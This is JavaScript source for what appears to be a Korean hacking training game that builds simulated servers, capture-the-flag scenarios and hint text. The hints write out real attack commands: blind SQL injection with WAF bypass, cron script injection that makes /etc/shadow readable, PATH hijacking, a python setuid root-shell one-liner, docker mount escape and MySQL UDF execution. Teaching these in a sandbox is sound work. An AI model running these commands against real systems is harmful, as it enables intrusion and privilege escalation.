    ? [{ d: "🔎 gallery.php?id= 파라미터가 있어요. id=1' 로 작은따옴표를 넣어 SQL 에러(취약점)를 확인하세요." }, { d: "Blind라 데이터가 바로 안 보여요. ' AND 1=1-- - (참=정상) 과 ' AND 1=2-- - (거짓=빈 응답) 의 차이를 확인한 뒤, ASCII(SUBSTRING((SELECT password FROM users LIMIT 1,1),N,1))>K 로 한 글자씩 이진탐색하세요. sqlmap 으로 자동화도 가능해요. 어려움 모드는 WAF가 AND SLEEP/SUBSTRING 등을 막으니 인라인 주석(AN/**/D)·대소문자로 우회하세요." }, { d: '먼저 참/거짓 오라클을 확인해요.', cmd: "curl \"http://ubuntu-arena/gallery.php?id=1' AND 1=1-- -\"" }]
    : attackPath === 'webapp_scan'
    ? [{ d: '🔎 웹 서버가 있어요. ZAP, skipfish, dirb 중 하나로 종합 스캔을 시작하세요.' }, { d: 'zap-cli active-scan http://ubuntu-arena/ 또는 dirb http://ubuntu-arena/ 로 숨겨진 파일을 찾을 수 있어요.' }, { d: '이 명령으로 종합 스캔을 시작해요.', cmd: 'dirb http://ubuntu-arena/' }]
    : [{ d: '🔎 웹에 숨겨진 경로가 없나요? gobuster dir -u http://ubuntu-arena/ -w common.txt 로 탐색해 보세요.' }, { d: 'gobuster 결과에 /backup/ 디렉터리가 나와요. curl http://ubuntu-arena/backup/credentials.txt 를 확인해 보세요.' }, { d: '이 명령으로 백업 파일에서 접속 정보를 확인해요.', cmd: 'curl http://ubuntu-arena/backup/credentials.txt' }];
  const h2 = [{ d: '🔎 접속 정보를 알았으니 SSH로 서버에 들어가 보세요.' }, { d: 'ssh ' + sshUser + '@ubuntu-arena 로 접속하고 비밀번호(' + sshPw + ')를 넣어요.' }, { d: '이 명령으로 SSH 접속해요. (비번: ' + sshPw + ')', cmd: 'ssh ' + sshUser + '@ubuntu-arena' }];
  const pathChain = { web_recon: ['recon', 'enum', 'initacc'], brute_force: ['recon', 'bruteforce', 'initacc'], web_vuln: ['recon', 'webdisco', 'initacc'], dir_enum: ['recon', 'webdisco', 'initacc'], snmp_enum: ['recon', 'snmpenum', 'initacc'], x11_spy: ['recon', 'x11spy', 'initacc'], nfs_mount: ['recon', 'nfsdisco', 'initacc'], ftp_upload: ['recon', 'ftpupload', 'initacc'], sqli_login: ['recon', 'sqlinject', 'valid'], sqli_union: ['recon', 'sqlinject', 'dbdump'], nosql_noauth: ['recon', 'nosqlaccess', 'dbdump'], db_pentest: ['recon', 'dbdump', 'valid'], ldap_enum: ['recon', 'ldapenum', 'initacc'], web_login_enum: ['recon', 'webenum', 'valid'], cookie_hijack: ['recon', 'cookiehijack', 'cookiesteal', 'valid'], ssrf_pivot: ['recon', 'ssrfaccess', 'pivot', 'initacc'], lfi_rce: ['recon', 'lfiread', 'filesteal', 'initacc'], jwt_forge: ['recon', 'jwtforge', 'tokenforged', 'valid'], dns_zone: ['recon', 'dnsrecon', 'enum', 'initacc'], blind_sqli: ['recon', 'sqlinject', 'dbdump', 'valid'], webapp_scan: ['recon', 'webdisco', 'cred'] };
  const pathTech = { web_recon: 'enum', brute_force: 'bruteforce', web_vuln: 'webdisco', dir_enum: 'webdisco', snmp_enum: 'snmpenum', x11_spy: 'x11spy', nfs_mount: 'nfsdisco', ftp_upload: 'ftpupload', sqli_login: 'sqlinject', sqli_union: 'sqlinject', nosql_noauth: 'nosqlaccess', db_pentest: 'dbdump', ldap_enum: 'ldapenum', web_login_enum: 'webenum', cookie_hijack: 'cookiehijack', ssrf_pivot: 'ssrfaccess', lfi_rce: 'lfiread', jwt_forge: 'jwtforge', dns_zone: 'dnsrecon', blind_sqli: 'sqlinject', webapp_scan: 'webdisco' };
  const pathCodex = { web_recon: ['portscan', 'enumuser', 'weakpw'], brute_force: ['portscan', 'weakpw'], web_vuln: ['portscan', 'enumuser'], dir_enum: ['portscan', 'enumuser'], snmp_enum: ['portscan', 'snmp', 'enumuser'], x11_spy: ['portscan', 'x11vuln', 'screencap'], nfs_mount: ['portscan', 'nfsleak', 'weakperm'], ftp_upload: ['portscan', 'activerecon', 'portclass'], sqli_login: ['portscan', 'sqli', 'rdbms', 'wafbypass'], sqli_union: ['portscan', 'sqli', 'unioninj', 'blob', 'wafbypass'], nosql_noauth: ['portscan', 'nosqlnoauth', 'rdbms'], db_pentest: ['portscan', 'weakpw', 'rdbms', 'dbfilepriv'], ldap_enum: ['portscan', 'ldapanon', 'enumuser'], web_login_enum: ['portscan', 'weberrenum', 'enumuser', 'weakpw'], cookie_hijack: ['portscan', 'burpsuite', 'cookietamper', 'httpintercept'], ssrf_pivot: ['portscan', 'ssrf', 'pivot', 'enumuser'], lfi_rce: ['portscan', 'lfi', 'filesteal', 'weakperm'], jwt_forge: ['portscan', 'jwtweakness', 'tokenforge', 'enumuser'], dns_zone: ['portscan', 'dnstransfer', 'enumuser'], blind_sqli: ['portscan', 'sqli', 'blindsqli', 'rdbms', 'wafbypass'], webapp_scan: ['portscan', 'owaspzap', 'enumuser'] };
  const pathRoute = { web_recon: 'SMTP VRFY / WP REST / finger 열거', brute_force: 'hydra 크랙', web_vuln: 'nikto → .env', dir_enum: 'gobuster → backup', snmp_enum: 'snmp-check → 계정 열거', x11_spy: 'xspy → 비밀번호 도청', nfs_mount: 'showmount → mount → 파일 탐색', ftp_upload: 'ftp upload → ssh', sqli_login: "SQLi ' OR 1=1 → 로그인 우회", sqli_union: 'sqlmap → DB 덤프', nosql_noauth: 'mongo → DB 덤프', db_pentest: 'hydra → mysql → 해시·load_file → SSH 피벗', ldap_enum: 'ldapsearch → 사용자 열거', web_login_enum: '에러 메시지 차이 → 계정 열거 → hydra', cookie_hijack: 'BurpSuite → 쿠키 변조 → 관리자 패널', ssrf_pivot: 'SSRF → 내부 피벗 → 관리 패널', lfi_rce: 'LFI 경로순회 → 파일 탈취 → SSH 키', jwt_forge: 'JWT 디코드 → 비밀키 크랙 → 토큰 위조', dns_zone: 'dig axfr → 숨겨진 호스트 열거', blind_sqli: 'Blind SQLi → DB 버전·데이터 추출', webapp_scan: 'ZAP/Skipfish/dirb → .env 노출' };
  // 진입점 단서 주석을 랜딩 페이지 소스에 항상 포함(일부 경로가 / 를 덮어쓴 경우에도)
  { const land = webPages['http://ubuntu-arena/']; if (land && land.body && land.body.indexOf(plant) === -1) { land.body = /<head>/i.test(land.body) ? land.body.replace(/<head>/i, '<head>\n' + plant) : plant + '\n' + land.body; } }
  // 도메인 별칭: 모든 ubuntu-arena 페이지를 www.ubuntu-arena.com / ubuntu-arena.com 에서도 조회 가능하게
  { const extra = {}; for (const k in webPages) { const mm = k.match(/^http:\/\/ubuntu-arena(\/.*|)$/); if (mm) { extra['http://www.ubuntu-arena.com' + mm[1]] = webPages[k]; extra['http://ubuntu-arena.com' + mm[1]] = webPages[k]; } } Object.assign(webPages, extra); }
  return { ip, ports: uniqPorts, webPages, sshUser, sshPw, attackPath, goal1Label, niktoFinds, gobusterFinds, missionNote,
    hashFile, crackedHash, snmpCommunity, nfsExport, nfsCredFile, rabbitHoles, decoys,
    sqliData, nosqlData, smtpUsers, dbPentest: dbData, ldapData, webLoginData, cookieData,
    ssrfData, lfiData, jwtData, dnsData, blindSqliData, webappScanData,
    hints: { 0: h0, 1: h1, 2: h2 },
    codexes: pathCodex[attackPath],
    chain: pathChain[attackPath],
    accessTech: pathTech[attackPath],
    routeLabel: pathRoute[attackPath],
  };
}

function caseCore(seed, opt) {
  const rng = seedRng('case:' + seed), pick = a => a[Math.floor(rng() * a.length)];
  const th = pick(THEMES), org = pick(th.orgs), foot = pick(th.foot), tgt = pick(th.targets), other = th.targets.find(t => t.u !== tgt.u) || th.targets[0];
  const _dkSpot = (typeof G !== 'undefined' && G.diff) || 'normal';
  const spotK = pick(SPOTS_BY_DIFF[_dkSpot] || SPOTS_BY_DIFF.normal), flawK = pick(Object.keys(FLAWS));
  const w1 = pick(th.words), w2 = pick(th.words.filter(w => w !== w1)), pw = `${w1}-${w2}-${2021 + Math.floor(rng() * 6)}`;
  const dw1 = pick(th.words), dw2 = pick(th.words.filter(w => w !== dw1)), dpw = `${dw1}_${dw2}${10 + Math.floor(rng() * 89)}`;
  const hpUser = pick(['svc-audit', 'monitor', 'test-acc', 'old-admin']);
  const daily = !!(opt && opt.daily), caseNo = daily ? seed.slice(5, 7) + '/' + seed.slice(7, 9) : seed;
  const _dk = (typeof G !== 'undefined' && G.diff) || 'normal';
  const pivot = !(opt && opt.cfg) && rng() < (_dk === 'easy' ? 0 : _dk === 'hard' ? 0.8 : 0.4);
  const pivotHost = pivot ? th.pivotHost : null;
  const pivotIp = pivot ? '10.66.10.' + (1 + Math.floor(rng() * 254)) : null;
  const pw3 = pick(th.words), pw4 = pick(th.words.filter(w => w !== pw3));
  const pivotPw = pivot ? `${pw3.toLowerCase()}-${pw4.toLowerCase()}${10 + Math.floor(rng() * 89)}` : null;
  return { seed, daily, caseNo, th, org, foot, tgt, other, spotK, flawK, flaw: FLAWS[flawK], pw, dpw, hpUser,
    home: '/home/' + foot.u, memoFile: pick(['notes.txt', 'todo.txt', 'handover.txt']), confPath: `/etc/${th.dir}/db.conf`, scriptPath: `/opt/${th.dir}/backup.sh`,
    noise: () => pick(th.noise), pick, pivot, pivotHost, pivotIp, pivotPw };
}

/* ── 창(공격) ── */
function genCase(seed, opt) {
  const c = caseCore(seed, opt), { th, org, foot, tgt, other, pw, dpw, hpUser, home, memoFile, confPath, scriptPath } = c;
  const cfg = opt && opt.cfg, OPEN = {}, DEC = {}, FL = cfg ? cfg.flaws : [c.flawK]; // 자리 상태: 열림(실제 비번)·미끼(가짜 비번)·막음(없음)
  (cfg ? cfg.open : [c.spotK]).forEach(k => OPEN[k] = 1); if (cfg) (cfg.decoy || []).forEach(k => DEC[k] = 1);
  const spotK = ['memo', 'conf', 'script', 'hist', 'sniff', 'memdump', 'keyfile', 'token'].find(k => OPEN[k]), flawK = ['all', 'cat', 'perm', 'suid', 'cron', 'cronrw', 'docker', 'solaris', 'mysql_udf', 'cap_abuse', 'path_hijack', 'passwd_write', 'kernel'].find(k => FL.includes(k)), flaw = FLAWS[flawK]; // 힌트가 안내할 대표 경로
  const fakePw = k => { const r = seedRng('decoy:' + seed + ':' + k), p = a => a[Math.floor(r() * a.length)]; const a = p(th.words), b = p(th.words.filter(x => x !== a)); return `${a}_${b}${10 + Math.floor(r() * 89)}`; }; // 자리별 가짜 비번(결정적)
  const secret = k => OPEN[k] ? pw : DEC[k] ? fakePw(k) : null, decoyPws = Object.keys(DEC).map(fakePw); // 그 자리에 보일 비번(진짜/가짜/없음)
  const sM = secret('memo'), sC = secret('conf'), sH = secret('hist'), sS = secret('script');
  const todo = th.todo.map(t => '- ' + t).join('\n'), fill = Object.entries(th.filler);
  const handNote = `- ${tgt.who}님이 자리 비우면서 ${tgt.u} 계정을 맡김`;
  const memoBody = `할 일 메모 (${foot.who})\n${todo}\n${handNote}` + (sM ? `\n  임시 비번: ${sM}  (돌아오면 바꾼다고 함!)` : '') + '\n- flag는 /root 에 있다던데…';
  const histBody = `ls\ncd ${home}\ncat ${memoFile}` + (sH ? `\nmysql -u ${tgt.u} -p${sH} -e "select 1"  # ${tgt.who}가 알려준 접속` : '');
  const dbIp = '10.66.50.34', bkIp = '10.66.50.9';
  const confBody = `[database]\nuser = ${tgt.u}\n` + (sC ? `# 공용 계정 비번(임시): ${sC}\n` : '# 비번은 금고(vault)에서 받아 쓰기 — 여기 적지 말 것\n') + 'host = ' + dbIp;
  const scriptBody = `#!/bin/sh\n# ${org} 야간 백업 — ${tgt.who} 작성\n` + (sS ? `PASS="${sS}"\nrsync -a -e "sshpass -p $PASS ssh" /srv/ ${tgt.u}@${bkIp}:/backup/\n` : 'rsync -a /srv/ /backup/   # 접속정보는 ~/.netrc 참고\n');
  const _mysqlPw = FL.includes('mysql_udf') ? 'Mysql_r00t!' + seed.slice(0, 4) : null;
  const fsExtra = () => {
    const hard = cfg ? false : !(typeof M !== 'undefined' && M && M.diff && M.diff.guide); // 글로벌 허니팟은 무한/오늘의 사건 전용(도전장은 자리별 미끼)
    let _tgtSshDir = null, _srvEnv = null;
    const mineKids = { [memoFile]: F(foot.u, 'all', memoBody), [fill[0][0]]: F(foot.u, 'all', fill[0][1]), [fill[1][0]]: F(foot.u, 'all', fill[1][1]), '.bash_history': F(foot.u, [foot.u], histBody) };
    if (cfg) mineKids['readme.txt'] = F(foot.u, 'all', `DB 접속은 ${confPath}, 백업은 ${scriptPath} 참고.\n배포·백업은 ${tgt.who}(${tgt.u} 계정) 담당.`);
    else if (spotK === 'conf' || spotK === 'script') mineKids['readme.txt'] = F(foot.u, 'all', `DB 접속은 ${spotK === 'conf' ? confPath : scriptPath} 참고.\n배포·백업은 ${tgt.who}(${tgt.u} 계정) 담당.`);
    if (hard) mineKids['credentials-old.txt'] = F(foot.u, 'all', `예전 점검용 계정 메모\n- ${hpUser} 비번: ${dpw}\n  (보안팀이 "쓰지 말고 감시용으로 남겨둔다"고 했음)`);
    const etcKids = {
      passwd: F('root', 'all', `root:x:0:0:root:/root:/bin/bash\n${foot.u}:x:1000:1000::/home/${foot.u}:/bin/bash\n${tgt.u}:x:1001:1001::/home/${tgt.u}:/bin/bash\n${other.u}:x:1002:1002::/home/${other.u}:/bin/bash` + (hard ? `\n${hpUser}:x:1099:1099::/home/${hpUser}:/bin/bash` : '')),
      shadow: F('root', ['root'], '(비밀번호 해시 — root만 읽을 수 있음)'), hostname: F('root', 'all', 'ubuntu-arena'),
      sudoers: F('root', ['root'], '# /etc/sudoers (root 전용). sudo -l 로 내 권한만 확인하세요.'), [th.dir]: D({ 'db.conf': F('root', 'all', confBody) }),
    };
    const flagContent = `arena{${th.key}_${spotK}_${flawK}}  🏴  — ${org}의 보석을 손에 넣었다!`;
    const optKids = { [th.dir]: D({ 'backup.sh': F('root', 'all', scriptBody) }) };
    const usrKids = {};
    const tmpKids = {};
    const varKids = { log: D({ 'auth.log': F('root', ['root'], '(접근 기록 — root 전용)'), syslog: F('root', 'all', th.log) }) };
    if (FL.includes('suid')) {
      if (!usrKids.local) usrKids.local = D({});
      usrKids.local.children.bin = D({ viewer: { t: 'f', own: 'root', read: 'all', content: '#! ELF setuid — /usr/local/bin/viewer: root 소유 SUID 바이너리 (파일 뷰어)', suid: true } });
    }
    if (FL.includes('cron')) {
      const cleanPath = `/opt/${th.dir}/cleanup.sh`;
      optKids[th.dir].children['cleanup.sh'] = F(tgt.u, 'all', `#!/bin/sh\n# ${org} 정리 스크립트 — root cron이 매분 실행\nfind /tmp -name "*.bak" -mtime +7 -delete`);
      optKids[th.dir].children['cleanup.sh'].writable = true;
      varKids.spool = D({ cron: D({ crontabs: D({ root: F('root', 'all', `# root crontab\n* * * * * ${cleanPath}`) }) }) });
    }
    if (FL.includes('cronrw')) {
      etcKids.hackerhouse = D({ 'rootrun.sh': { t: 'f', own: 'root', read: 'all', writable: true, content: '#!/bin/sh\n# System maintenance — root cron runs every minute\nlogrotate /etc/logrotate.conf\nfind /tmp -name "*.bak" -mtime +7 -delete' } });
      varKids.spool = D({ cron: D({ crontabs: D({ root: F('root', 'all', '#ident  "@(#)root     1.21    04/03/23 SMI"\n#\n# The root crontab should be used to perform accounting data collection.\n#\n10 3 * * * /usr/sbin/logadm\n15 3 * * 0 /usr/lib/fs/nfs/nfsfind\n30 3 * * * [ -x /usr/lib/gss/gsscred_clean ] && /usr/lib/gss/gsscred_clean\n#\n# The rtc command is run to adjust the real time clock if and when\n# daylight savings time changes.\n#\n1 2 * * * [ -x /usr/sbin/rtc ] && /usr/sbin/rtc -c > /dev/null 2>&1\n#10 3 * * * /usr/lib/krb5/kprop_script ___slave_kdcs___\n* * * * * /etc/hackerhouse/rootrun.sh\n#') }) }) });
    }
    if (FL.includes('docker')) {
      varKids.run = D({ 'docker.sock': F('root', 'all', '(docker 소켓)') });
    }
    if (FL.includes('solaris')) {
      mineKids['Desktop'] = D({
        'exp.tar.Z': F(foot.u, 'all', '(compressed exploit archive — gunzip exp.tar.Z 로 풀기)'),
      });
    }
    if (_mysqlPw) {
      etcKids.mysql = D({ 'app.cnf': F('root', 'all', `[client]\nuser = root\npassword = ${_mysqlPw}\nhost = 127.0.0.1\nport = 3306\n\n# ${org} 애플리케이션 DB 접속 설정\n# TODO: vault로 비밀번호 이관 필요`) });
    }
    if (FL.includes('cap_abuse')) {
      c.capData = { binary: '/usr/bin/python3', cap: 'cap_setuid' };
    }
    if (FL.includes('path_hijack')) {
      const cleanPath = `/opt/${th.dir}/cleanup.sh`;
      optKids[th.dir].children['cleanup.sh'] = F('root', ['root'], `#!/bin/sh\n# ${org} 정리 스크립트 — root cron이 매분 실행\nservice restart\nfind /tmp -name "*.bak" -mtime +7 -delete`);
      varKids.spool = D({ cron: D({ crontabs: D({ root: F('root', 'all', `# root crontab\n* * * * * ${cleanPath}`) }) }) });
    }
    if (FL.includes('passwd_write')) {
      etcKids.passwd = F('root', 'all', `root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\n${foot.u}:x:1000:1000:${foot.u}:/home/${foot.u}:/bin/bash\n${tgt.u}:x:1001:1001:${tgt.u}:/home/${tgt.u}:/bin/bash`);
      etcKids.passwd.writable = true;
    }
    if (FL.includes('kernel')) {
      c.kernelData = { version: '5.8.0-63-generic', cve: 'CVE-2022-0847', name: 'DirtyPipe' };
    }
    if (OPEN['sniff'] || DEC['sniff']) {
      const sPw = OPEN['sniff'] ? pw : fakePw('sniff');
      tmpKids['capture.pcap'] = F('root', 'all', `--- pcap 캡처 (tcpdump -r capture.pcap) ---\nFrame 1: 10.66.50.2 → ${dbIp}  HTTP  POST /login\n  Content-Type: application/x-www-form-urlencoded\n  user=${tgt.u}&password=${sPw}\nFrame 2: ${dbIp} → 10.66.50.2  HTTP  200 OK\n  Set-Cookie: session=abc123\n---\n# TLS가 아닌 평문 HTTP 로그인 — 비밀번호 노출!`);
    }
    let _procDir = null;
    if (OPEN['memdump'] || DEC['memdump']) {
      const mPw = OPEN['memdump'] ? pw : fakePw('memdump');
      const procKids = { '1': D({ environ: F('root', ['root'], 'HOME=/root\nPATH=/usr/sbin:/usr/bin'), cmdline: F('root', 'all', '/sbin/init') }) };
      procKids['4821'] = D({ environ: F(tgt.u, 'all', `HOME=/home/${tgt.u}\nDB_HOST=${dbIp}\nDB_USER=${tgt.u}\nDB_PASS=${mPw}\nPATH=/usr/bin:/bin`), cmdline: F(tgt.u, 'all', `python3 /opt/${th.dir}/app.py`) });
      _procDir = D(procKids);
    }
    if (OPEN['keyfile'] || DEC['keyfile']) {
      const keyReal = OPEN['keyfile'];
      _tgtSshDir = D({ 'id_rsa': F(tgt.u, 'all', keyReal ? `-----BEGIN RSA PRIVATE KEY-----\nMIIEpAIBAAKCAQEA... (${tgt.u} 개인키 — 권한 느슨!)\n-----END RSA PRIVATE KEY-----` : `-----BEGIN RSA PRIVATE KEY-----\nProc-Type: 4,ENCRYPTED\nDEK-Info: AES-256-CBC\n... (암호화된 키 — passphrase 필요)\n-----END RSA PRIVATE KEY-----`), 'authorized_keys': F(tgt.u, 'all', `ssh-rsa AAAA... ${tgt.u}@${org}`) });
    }
    if (OPEN['token'] || DEC['token']) {
      const tPw = OPEN['token'] ? pw : fakePw('token');
      _srvEnv = F(tgt.u, 'all', `# ${org} 서비스 환경 변수\nAPP_SECRET=changeme\nDB_HOST=${dbIp}\nAPI_TOKEN=${tPw}\nADMIN_USER=${tgt.u}\n# 이 토큰으로 관리자 API에 접속 가능`);
    }
    const tgtHomeKids = { README: F(tgt.u, 'all', `${tgt.who}의 작업 계정.\nsudo 로 정해진 작업을 돌린다.`) };
    if (_tgtSshDir) tgtHomeKids['.ssh'] = _tgtSshDir;
    const srvWebKids = { 'index.html': F(tgt.u, 'all', th.web) };
    if (_srvEnv) srvWebKids['.env'] = _srvEnv;
    return {
      home: D({ [foot.u]: { t: 'd', own: foot.u, children: mineKids }, [tgt.u]: { t: 'd', own: tgt.u, children: tgtHomeKids }, [other.u]: { t: 'd', own: other.u, children: { 'private.txt': F(other.u, [other.u], '(남의 파일 — 접근 불가)') } } }),
      etc: D(etcKids), opt: D(optKids), usr: D(usrKids),
      var: D(varKids),
      srv: D({ web: D(srvWebKids) }),
      tmp: D(tmpKids),
      ...(_procDir ? { proc: _procDir } : {}),
      root: { t: 'd', own: 'root', read: ['root'], children: { 'flag.txt': F('root', FL.includes('perm') ? ['root', tgt.u] : ['root'], flagContent) } },
    };
  };
  const users = { [foot.u]: { sudo: [] }, [tgt.u]: { pw, sudo: FL.reduce((a, k) => a.concat(FLAWS[k].sudo), []), docker: FL.includes('docker'), cron: FL.includes('cronrw') }, [hpUser]: { pw: dpw, sudo: [], trap: true } };
  const spot0 = {
    memo: [{ d: `🔎 어디부터 조사할까요? 먼저 whoami·id 로 내가 누구인지 보고, 지금 계정의 홈(${home})에 남이 흘린 게 없는지 ls 로 훑어봐요. 비밀은 보통 사람이 적어 둔 곳에 있어요.` }, { d: `${memoFile} 라는 메모 안에 ${tgt.u} 계정의 "임시 비번" 한 줄이 적혀 있어요.` }, { d: '이 명령으로 메모를 열어 비번을 확인해요.', cmd: `cat ${home}/${memoFile}` }],
    conf: [{ d: '🔎 사람 메모엔 없네요. 서비스는 어딘가의 "설정 파일"로 DB에 붙어요. 내 홈의 안내문(readme)이나 /etc 아래 설정을 조사해 접속 정보가 새는지 보세요.' }, { d: `${confPath} 안에 ${tgt.u} 계정의 임시 비번이 주석으로 적혀 있어요.` }, { d: '이 명령으로 설정 파일을 열어 비번을 확인해요.', cmd: `cat ${confPath}` }],
    hist: [{ d: '🔎 파일엔 안 보이면, 사람이 "쳤던 명령"을 봐요. 셸은 지난 명령을 숨김 파일(ls -a 로 보이는 .bash_history)에 남겨요. 거기 비번이 섞여 있을지 조사해 보세요.' }, { d: `${home}/.bash_history 를 보면 mysql 접속 명령에 ${tgt.u}의 비번이 -p 뒤에 붙어 있어요.` }, { d: '이 명령으로 명령 기록을 열어 비번을 확인해요.', cmd: 'cat ~/.bash_history' }],
    script: [{ d: '🔎 자동화 스크립트는 남이 접속하려고 비번을 적어 두기 쉬워요. 백업·배포 스크립트(/opt 아래나 readme가 가리키는 곳)를 조사해 하드코딩된 비번이 없는지 보세요.' }, { d: `${scriptPath} 안에 접속 비번이 PASS= 로 하드코딩돼 있어요.` }, { d: '이 명령으로 스크립트를 열어 비번을 확인해요.', cmd: `cat ${scriptPath}` }],
    sniff: [{ d: '🔎 파일 말고 네트워크도 단서가 돼요. /tmp 에 패킷 캡처 파일(.pcap)이 없는지 조사해 보세요. 평문 프로토콜(HTTP/FTP)이면 비밀번호가 그대로 보여요.' }, { d: '/tmp/capture.pcap 에 HTTP POST 로그인 패킷이 있어요 — 비밀번호가 평문으로 찍혀 있어요.' }, { d: '이 명령으로 캡처 파일을 열어 비번을 확인해요.', cmd: 'cat /tmp/capture.pcap' }],
    memdump: [{ d: '🔎 파일에 없다면 실행 중인 프로세스의 메모리를 봐요. /proc/PID/environ 에는 프로세스 환경변수가 평문으로 남아 있어요. ps aux 로 프로세스를 찾고 environ을 열어 보세요.' }, { d: `/proc/4821/environ 에 DB_PASS= 로 ${tgt.u} 계정의 비밀번호가 평문으로 적혀 있어요.` }, { d: '이 명령으로 프로세스 환경변수에서 비번을 확인해요.', cmd: 'cat /proc/4821/environ' }],
    keyfile: [{ d: `🔎 비밀번호가 아니라 "열쇠"를 찾아야 할 때도 있어요. 다른 사용자의 홈 디렉터리에 .ssh 폴더가 있는지 ls -la /home/${tgt.u}/ 로 조사해 보세요.` }, { d: `/home/${tgt.u}/.ssh/id_rsa 에 ${tgt.u}의 SSH 개인키가 있고, 권한이 느슨해서 아무나 복사할 수 있어요!` }, { d: '이 명령으로 SSH 개인키를 확인해요.', cmd: `cat /home/${tgt.u}/.ssh/id_rsa` }],
    token: [{ d: '🔎 웹 서비스의 환경 설정에 토큰·API 키가 있으면 비밀번호 없이 권한을 쓸 수 있어요. /srv/web 아래 숨김 파일(.env)이 없는지 ls -a /srv/web/ 으로 조사해 보세요.' }, { d: '/srv/web/.env 에 API_TOKEN 이 적혀 있어요 — 이 토큰은 관리자 계정의 비밀번호와 같아요.' }, { d: '이 명령으로 환경 파일에서 토큰을 확인해요.', cmd: 'cat /srv/web/.env' }],
  }[spotK];
  const flaw2 = {
    all: [{ d: `🔎 계정을 바꿨어요. 이 계정은 root로 뭘 할 수 있을까요? 권한상승의 첫 수는 "내 권한 조사"예요 — sudo -l 로 확인해 보세요.` }, { d: 'sudo -l 이 (ALL) 이에요 — 무엇이든 root로 실행할 수 있다는 뜻. flag를 cat 해요.' }, { d: '이 명령으로 보석(flag)을 열어요.', cmd: 'sudo cat /root/flag.txt' }],
    cat: [{ d: `🔎 이 계정은 root로 뭘 할 수 있을까요? sudo -l 로 허용된 명령을 조사해, 민감 파일을 읽을 틈이 있는지 보세요.` }, { d: 'sudo -l 에 /bin/cat 이 있어요 — "읽기 전용"처럼 보여도 root로 cat 하면 어떤 파일이든 읽혀요.' }, { d: '이 명령으로 보석(flag)을 열어요.', cmd: 'sudo cat /root/flag.txt' }],
    perm: [{ d: `🔎 이 계정의 권한을 조사해요. sudo -l 로 봤는데 아무것도 없다면? 그땐 flag 파일 자체의 권한(ls -l)이 느슨하지 않은지 보세요.` }, { d: 'sudo 권한이 없네요. 대신 /root/flag.txt 의 파일 권한이 느슨해서 이 계정도 그냥 읽을 수 있어요.' }, { d: '이 명령으로 보석(flag)을 바로 열어요. (sudo 없이)', cmd: 'cat /root/flag.txt' }],
    suid: [{ d: `🔎 sudo가 안 되면 다른 방법이 있어요. setuid 비트가 걸린 프로그램이 없는지 find / -perm -4000 으로 조사해 보세요.` }, { d: '/usr/local/bin/viewer 에 SUID 비트가 걸려 있어요. 이 프로그램은 root 권한으로 파일을 읽어요.' }, { d: '이 명령으로 보석(flag)을 열어요.', cmd: '/usr/local/bin/viewer /root/flag.txt' }],
    cron: [{ d: `🔎 sudo도 없고 SUID도 없어요. root가 돌리는 cron 작업이 뭔지 crontab -l 이나 /var/spool/cron 을 조사해 보세요.` }, { d: `root cron이 ${scriptPath.replace('backup', 'cleanup')}를 매분 돌리는데 이 파일이 ${tgt.u} 소유예요. 명령을 주입할 수 있어요.` }, { d: '이 명령으로 cleanup.sh에 flag 복사 명령을 주입하세요. cron이 실행하면 /tmp/flag.txt가 생겨요.', cmd: `echo cat /root/flag.txt > /tmp/flag.txt > ${scriptPath.replace('backup', 'cleanup')}`, cmd2: 'cat /tmp/flag.txt' }],
    cronrw: [{ d: `🔎 sudo도 SUID도 없어요. 세계 쓰기 가능(world-writable)한 파일이 있는지 find / -perm -002 로 조사해 보세요. root cron이 도는 스크립트를 쓸 수 있다면?` }, { d: 'find 결과에 /etc/hackerhouse/rootrun.sh 가 있고, root crontab이 이 파일을 매분 돌려요. echo >> 로 명령을 추가할 수 있어요.' }, { d: '이 명령으로 shadow 파일의 권한을 변경하세요.', cmd: 'echo chmod 777 /etc/shadow >> /etc/hackerhouse/rootrun.sh', cmd2: 'cat /etc/shadow' }],
    docker: [{ d: `🔎 sudo도 SUID도 없어요. 하지만 groups 를 쳐보면 docker 그룹에 속해 있지 않나요? docker로 호스트 파일을 볼 수 있어요.` }, { d: 'docker 그룹이면 docker run -v /root:/mnt alpine cat /mnt/flag.txt 로 호스트의 /root를 마운트해 읽을 수 있어요.' }, { d: '이 명령으로 보석(flag)을 열어요.', cmd: 'docker run -v /root:/mnt alpine cat /mnt/flag.txt' }],
    solaris: [{ d: `🔎 SSH로 접속했어요! 홈의 Desktop 폴더에 FTP로 올려둔 압축 파일이 있어요. 압축을 풀고 익스플로잇을 실행해 보세요.` }, { d: 'cd ~/Desktop → gunzip exp.tar.Z → tar -xvf exp.tar → mv su.so.2.1011x su.so.2 → AT=1 ./exp.x 순서로 Solaris CDE 취약점(CVE-2017-3622)을 이용하면 root 권한을 얻어요.' }, { d: '이 명령으로 Desktop으로 이동하세요.', cmd: 'cd ~/Desktop', cmd2: 'cat /root/flag.txt' }],
    mysql_udf: [{ d: '🔎 sudo도 SUID도 없어요. 하지만 MySQL 서버가 돌고 있어요. /etc/mysql/ 아래 설정 파일에 DB root 비밀번호가 평문으로 적혀 있지 않은지 확인해 보세요.' }, { d: 'cat /etc/mysql/app.cnf → MySQL root 비밀번호 발견! mysql -u root -p 로 DBA 접속 후 UDF(sys_exec)를 생성해 OS 명령을 실행할 수 있어요.' }, { d: '이 명령으로 MySQL 설정 파일을 확인하세요.', cmd: 'cat /etc/mysql/app.cnf', cmd2: 'cat /root/flag.txt' }],
    cap_abuse: [{ d: '🔎 sudo도 SUID도 없어요. Linux Capability가 설정된 바이너리가 없는지 getcap -r / 2>/dev/null 으로 조사해 보세요.' }, { d: 'python3에 cap_setuid capability가 설정되어 있어요! python3로 setuid(0)을 호출하면 root 셸을 얻을 수 있어요.' }, { d: '이 명령으로 root 셸을 획득하세요.', cmd: 'python3 -c "import os;os.setuid(0);os.system(\'/bin/bash\')"', cmd2: 'cat /root/flag.txt' }],
    path_hijack: [{ d: '🔎 sudo도 SUID도 없어요. root cron이 실행하는 스크립트가 절대 경로 없이 명령을 호출하지 않는지 조사해 보세요. cat /etc/crontab 과 스크립트 내용을 확인하세요.' }, { d: 'root cron 스크립트에서 "service restart"를 절대 경로 없이 호출해요. PATH를 조작해 같은 이름의 악성 스크립트를 실행시킬 수 있어요.' }, { d: '이 명령으로 가짜 service 스크립트를 만드세요.', cmd: 'echo "cp /root/flag.txt /tmp/flag.txt && chmod 777 /tmp/flag.txt" > /tmp/service && chmod +x /tmp/service', cmd2: 'cat /tmp/flag.txt' }],
